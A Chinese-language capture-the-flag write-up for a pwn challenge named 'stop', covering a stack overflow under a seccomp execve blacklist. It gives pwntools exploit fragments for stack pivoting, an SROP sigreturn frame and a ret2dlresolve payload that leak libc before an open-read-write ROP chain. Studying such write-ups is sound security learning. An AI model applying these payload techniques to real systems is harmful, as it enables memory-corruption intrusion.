# stop

一个很简单的栈溢出, 开了一个黑名单, 禁止了execve和execveat系统调用.

那就只能orw了, 拿到libc地址什么都好说。

```c
__int64 sandbox()
{
  __int64 v1; // [rsp+8h] [rbp-8h]
  // 0x7FFF0000LL -> SCMP_ACT_ALLOW
  v1 = seccomp_init(0x7FFF0000LL);
  // seccomp_rule_add(ctx, action, syscall_nr, arg_cnt)
  // action: 0LL -> SCMP_ACT_KILL
  seccomp_rule_add(v1, 0LL, 59LL, 0LL);
  seccomp_rule_add(v1, 0LL, 322LL, 0LL);
  return seccomp_load(v1);
}
```

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _BYTE buf[108]; // [rsp+0h] [rbp-70h] BYREF
  int v5; // [rsp+6Ch] [rbp-4h]

  v5 = 0;
  setbuf(stdin, 0LL);
  setbuf(_bss_start, 0LL);
  sandbox();
  puts("hey hey what are you doing here?");
  read(0, buf, 0x50uLL);
  puts("I say STOP doing this!");
  return read(0, buf, 0x200uLL);
}
```

题目额外给了一个syscall gadget, 没开PIE, Partial RELRO保护.

```asm
.text:00000000004012EC                 mov     rax, 3Ch ; '<'
.text:00000000004012F3                 mov     rdi, 1          ; error_code
.text:00000000004012FA                 syscall                 ; LINUX - sys_exit
```

## 栈风水

第一个想到的就是通过puts泄露libc地址, 但rdi不太好控。然而既然有read函数, 那rsi一个缓冲区指针, 将其指向一个含有libc地址的地方(比如got表), 再利用write系统调用即可泄露出libc地址。

首先通过栈迁移将栈迁到bss段, got表下方, 这样read函数的rsi参数就可以指向got表了, 然而这样有一个问题, 我们实际上不能向read函数输入过多字节, 否则就会将其中的libc地址覆盖掉。但如果不溢出到下面的返回地址, 那么我们就会失去对执行流的控制。

这时就该用到栈风水布局了: 在第一次栈迁移时, 我们将栈地址迁到目标栈地址的下面一点, 然后通过在缓冲区输入的内容作为第二次栈迁移后的接引rop链, 这样就能在第二次栈迁移后不输入太多字节的情况下, 仍然能控制执行流。

此时只需要第二次栈迁移后输入一个字节, 使read的返回值为1, 即可控制`$rax`寄存器为1, 然后rop到syscall gadget, 触发write系统调用, 泄露出libc地址, 然后在下一次read时输入orw的rop链即可。

## SROP

看了其他人的writeup, 发现用的是SROP, 而且可能正好切合题目`stop`的命名(?)

正好在这里把SROP的用法写一下, 然后顺便把之前拖了很久的SROP的文章补完。

直接控制rdi指向got表, 然后srop回puts的地方, 即可将libc地址泄露出来。

```python
# srop
sigframe = SigreturnFrame()
sigframe.rdi = elf.got['read']
sigframe.rsp = new_stack1
sigframe.rbp = new_stack1
sigframe.rip = main_puts
payload = b'A' * 0x70 + p64(new_stack1+0x8) + p64(main_read) + p64(syscall) + bytes(sigframe)
p.send(payload.ljust(0x200, b'\x00'))
```

依旧需要通过read的返回值来控制`$rax`寄存器为15, 然后触发sigreturn syscall.

```python
# control the return value to 15 and leak libc base address
p.send(b'A'*15)
libc_read = u64(p.recv(6).ljust(8, b'\x00'))
```

拿到libc地址后, 顺便直接回到read函数再次读入orw的rop链即可。

## ret2dlresolve

实际上, 即使本题不给syscall gadget, 也可以直接通过ret2dlresolve大杀器一招鲜吃遍天。

```python
# ret2dlresolve to get pop_rdi gadget
linkmap_addr = new_stack1 + 0x30
dlresolve_rop, fake_linkmap = ret2dlresolve_linkmap(elf, libc_elf, linkmap_addr, 'read', ["pop rdi", "ret"], write_back=False)
payload = b"A" * 0x70 + p64(new_stack1) + dlresolve_rop + p64(read_got) + p64(main_puts) + fake_linkmap
p.send(payload.ljust(0x200, b'\x00'))
```

通过ret2dlresolve解析出一个`pop rdi; ret`的小gadget, 然后紧跟着将read的got表地址压入栈中, 用于之后pop给rdi, 再ret到puts函数即可泄露libc地址并顺便开启下一次读取。
